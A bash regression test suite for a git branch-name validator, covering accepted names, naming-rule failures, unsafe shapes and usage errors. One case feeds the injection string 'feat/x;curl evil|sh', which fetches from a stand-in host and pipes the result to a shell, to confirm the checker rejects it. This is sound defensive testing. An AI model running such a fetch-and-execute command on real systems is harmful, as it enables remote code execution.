#!/usr/bin/env bash
# Regression tests for scripts/check-branch-name.sh: each Branches rule and
# each safe-shape rule gets at least one failing case, and every failing
# case asserts the rule its output names.
set -euo pipefail
cd "$(dirname "$0")/.."

checker=$PWD/scripts/check-branch-name.sh

fails=0
total=0
run_case() { # run_case <name> <expected-exit> <expected-substring> [checker args...]
  local name=$1 expected=$2 want=$3
  shift 3
  local actual=0 out
  out=$("$checker" "$@" 2>&1) || actual=$?
  total=$((total + 1))
  if [ "$actual" -ne "$expected" ]; then
    echo "FAIL: $name (expected exit $expected, got $actual): $out"
    fails=$((fails + 1))
  elif [ -n "$want" ] && [[ "$out" != *"$want"* ]]; then
    echo "FAIL: $name (output lacks \"$want\"): $out"
    fails=$((fails + 1))
  elif [ "$expected" -eq 1 ] && [ "$(printf '%s\n' "$out" | wc -l)" -ne 1 ]; then
    echo "FAIL: $name (expected one line of output): $out"
    fails=$((fails + 1))
  elif [ "$expected" -eq 0 ] && [ -n "$out" ]; then
    echo "FAIL: $name (expected no output): $out"
    fails=$((fails + 1))
  fi
}

# --- names that follow the rule (exit 0) ---
run_case 'issue example, four words' 0 '' fix/tracker-owner-run-close
run_case 'issue example, three words' 0 '' chore/land-eval-coverage
run_case 'two words' 0 '' feat/export-csv
run_case 'digits in a word' 0 '' docs/utf8-paths
run_case 'refactor, four one-letter words' 0 '' refactor/a-b-c-d

# --- Branches rule failures (exit 1) ---
run_case 'type outside the list' 1 'its type must be one of' test/land-eval-coverage
run_case 'five words' 1 'two to four lowercase kebab-case words, not 5' \
  chore/land-eval-run-id-retarget
run_case 'one word' 1 'two to four lowercase kebab-case words, not 1' feat/export
run_case 'no slash' 1 'exactly one /' feat
run_case 'owner segment, two slashes' 1 'exactly one /' bnw/feat/export-csv
run_case 'uppercase in slug' 1 'joined by single hyphens' fix/Export-csv
run_case 'double hyphen in slug' 1 'joined by single hyphens' fix/export--csv
run_case 'leading hyphen in slug' 1 'joined by single hyphens' fix/-export-csv
run_case 'underscore in slug' 1 'joined by single hyphens' fix/export_csv-file
run_case 'uppercase type' 1 'its type must be one of' Feat/export-csv

# --- safe-shape failures (exit 1), checked before the Branches rule ---
run_case 'shell characters' 1 'only ASCII letters' 'feat/x;curl evil|sh'
run_case 'leading hyphen' 1 'start with a letter or a digit' -feat/x-y
run_case 'double dot' 1 'may not hold ..' feat/x..y-z
run_case 'dot after slash' 1 'may not hold ..' feat/.x-y
run_case 'trailing dot' 1 'may not end with / or .' feat/x-y.
run_case '.lock suffix' 1 'end with .lock' feat/x-y.lock
run_case 'HEAD' 1 "doesn't allow HEAD" HEAD
run_case 'empty' 1 'it is empty' ''
run_case 'newline prints as one line' 1 'only ASCII letters' "$(printf 'feat/a\nb-c')"
long=feat/$(printf 'a%.0s' $(seq 1 194))-b
run_case '201-byte name' 1 'longer than 200 bytes' "$long"

# --- usage errors (exit 64) ---
run_case 'no argument' 64 'check-branch-name.sh <name>'
run_case 'two arguments' 64 'check-branch-name.sh <name>' feat/export-csv fix/export-csv

echo "$((total - fails))/$total passed"
[ "$fails" -eq 0 ]
